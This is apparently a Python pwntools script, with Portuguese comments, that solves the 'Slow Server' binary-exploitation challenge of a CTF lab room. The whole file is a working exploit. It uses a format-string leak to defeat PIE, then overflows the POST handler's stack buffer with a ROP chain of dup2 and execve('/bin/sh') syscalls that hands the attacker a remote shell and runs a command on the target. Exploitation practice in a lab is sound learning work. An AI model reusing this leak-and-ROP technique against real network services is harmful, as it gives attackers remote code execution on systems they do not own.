#!/usr/bin/env python3
"""Exploração do Slow Server da sala TryPwnMe Two.

Uso na Kali conectada à rede do laboratório:
    python3 trypwnmetwo_slowserver.py 10.10.10.10

Requer pwntools. A flag é lida diretamente do alvo; o script não contém a resposta.
"""

import argparse
import time

from pwn import context, p64, remote


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", help="IP da Lab Machine")
    parser.add_argument("--port", type=int, default=5555)
    parser.add_argument("--command", default="cat /home/ctf/flag.txt; echo")
    args = parser.parse_args()
    context.log_level = "error"

    def leak(index: int) -> int:
        with remote(args.host, args.port, timeout=5) as conn:
            conn.send(f"DEBUG %{index}$p X\r\n\r\n".encode())
            answer = conn.recvall(timeout=0.5).decode().strip()
        return int(answer, 16)

    # DEBUG passa o token path diretamente como formato para sprintf.
    pie_base = leak(113) - 0x181E  # ponteiro para main
    debug_path = leak(1)  # path do pedido DEBUG na pilha de main
    if pie_base & 0xFFF or leak(144) != pie_base + 0x1964:
        raise RuntimeError("Vazamento de PIE inconsistente; verifique a instância")

    # POST tem um byte a menos antes do path; memcpy põe a cópia 0x65 bytes
    # abaixo do path original. O endereço de /bin/sh precisa apontar à cópia.
    post_path = debug_path - 1
    copied_path = post_path - 0x65

    def syscall(number: int, rdi: int, rsi: int, rdx: int | None = None) -> list[int]:
        gadgets = [pie_base + 0x180B, number, pie_base + 0x1816, rdi,
                   pie_base + 0x1811, rsi]
        if rdx is not None:
            gadgets += [pie_base + 0x180D, rdx, 0]  # pop rdx; pop r12; ret
        return gadgets + [pie_base + 0x1813]  # syscall; ret

    # fd 3 é o listener; o cliente aceito ocupa fd 4.
    chain: list[int] = []
    for std_fd in (0, 1, 2):
        chain += syscall(33, 4, std_fd)  # dup2(4, std_fd)
    binsh_offset = 400
    chain += syscall(59, copied_path + binsh_offset, 0, 0)  # execve

    # handle_post_request copia 0x400 bytes no buffer [rbp-0x10].
    # O RBP salvo está no deslocamento 16 e o RIP salvo no deslocamento 24.
    payload = b"A" * 16 + p64(0) + b"".join(map(p64, chain))
    if len(payload) >= binsh_offset:
        raise RuntimeError("A cadeia ROP excedeu o espaço reservado")
    payload = payload.ljust(binsh_offset, b"B") + b"/bin/sh\x00"

    with remote(args.host, args.port, timeout=5) as conn:
        conn.send(b"POST " + payload)
        time.sleep(0.2)  # separa a leitura da requisição da leitura do body
        conn.send(b"X")
        time.sleep(0.2)
        conn.sendline(args.command.encode())
        print(conn.recvrepeat(0.8).decode(errors="replace"), end="")


if __name__ == "__main__":
    main()
